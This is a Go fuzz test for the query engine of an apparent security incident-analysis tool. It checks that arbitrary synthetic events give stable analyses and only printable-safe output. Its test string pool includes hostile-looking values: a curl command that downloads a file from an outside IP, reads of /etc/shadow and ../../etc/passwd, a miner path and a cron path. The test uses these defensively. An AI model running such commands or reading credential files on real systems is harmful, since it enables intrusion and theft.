package query

import (
	"fmt"
	"reflect"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
	"github.com/Vasant18/inquest/internal/fixture"
)

var pool = []string{"", "root", "deploy", "alice", "/etc/shadow", "/tmp/.x/miner", "/etc/cron.d/x", "203.0.113.9", "198.51.100.7", "10.0.0.11", "10.0.0.12", "web1", "db1",
	"curl -o /tmp/x http://203.0.113.9/a", "/usr/bin/curl", "/bin/bash", "x.example.net", evil, "<<<end of x>>>", "\x00", "../../etc/passwd", "a b", "user:x@y"}

// eventsFrom reads a fixed shape of events from bytes: each takes four bytes.
func eventsFrom(data []byte) []event.Event {
	var evs []event.Event
	kinds := event.Kinds
	for i := 0; i+4 <= len(data) && len(evs) < 400; i += 4 {
		b := data[i : i+4]
		p := func(k byte) string { return pool[int(k)%len(pool)] }
		e := event.Event{ID: fmt.Sprintf("f%04d", len(evs)), Kind: kinds[int(b[0])%len(kinds)], Host: []string{"web1", "db1", "app1", "web1"}[b[1]%4], Source: "fuzz",
			Time: fixture.Start.Add(time.Duration(int(b[2])*977+int(b[3])*131) * time.Second), PID: int(b[1]>>2) % 9, PPID: int(b[3]>>5) % 9,
			User: p(b[1]), Exe: p(b[2]), Cmd: p(b[3]), Path: p(b[0] >> 1), NewPath: p(b[2] >> 1), SrcIP: p(b[3] >> 1), DstIP: p(b[1] >> 1), Domain: p(b[0]),
			Raw: event.Raw{Source: "fuzz", Line: len(evs) + 1, Text: p(b[2])}, Attrs: map[string]string{"ses": fmt.Sprint(b[3] % 5), "ioc_value": p(b[0]), "ioc_type": "ip", "id": p(b[1]), "verdict": "clean"}}
		evs = append(evs, e)
	}
	return evs
}

// FuzzTheWholePipeline: any events, however odd, give an analysis that does not
// panic, is the same twice, and whose every answer is safe to print.
func FuzzTheWholePipeline(f *testing.F) {
	evs, _ := fixture.Case()
	var seed []byte
	for i := range evs {
		seed = append(seed, byte(i), byte(i*7), byte(i*13), byte(i*29))
	}
	f.Add(seed[:400])
	f.Add([]byte{})
	f.Add([]byte("0123456789abcdef0123456789abcdef"))
	f.Fuzz(func(t *testing.T, data []byte) {
		evs := eventsFrom(data)
		e := New(evs, fixture.Hosts, Config{})
		again := New(evs, fixture.Hosts, Config{})
		if !reflect.DeepEqual(e.AllFindings(), again.AllFindings()) || !reflect.DeepEqual(e.Result(), again.Result()) {
			t.Fatal("the same events gave two analyses")
		}
		for name, a := range everyAnswer(e) {
			eachString(reflect.ValueOf(a), "", func(path, s string) {
				if unsafeText(s, false) {
					t.Fatalf("%s%s has unsafe text: %q", name, path, s)
				}
			})
		}
		page, _ := e.Events(EventFilter{Limit: 5})
		_ = FormatPage(page)
		_ = FormatOverview(e.Overview())
	})
}
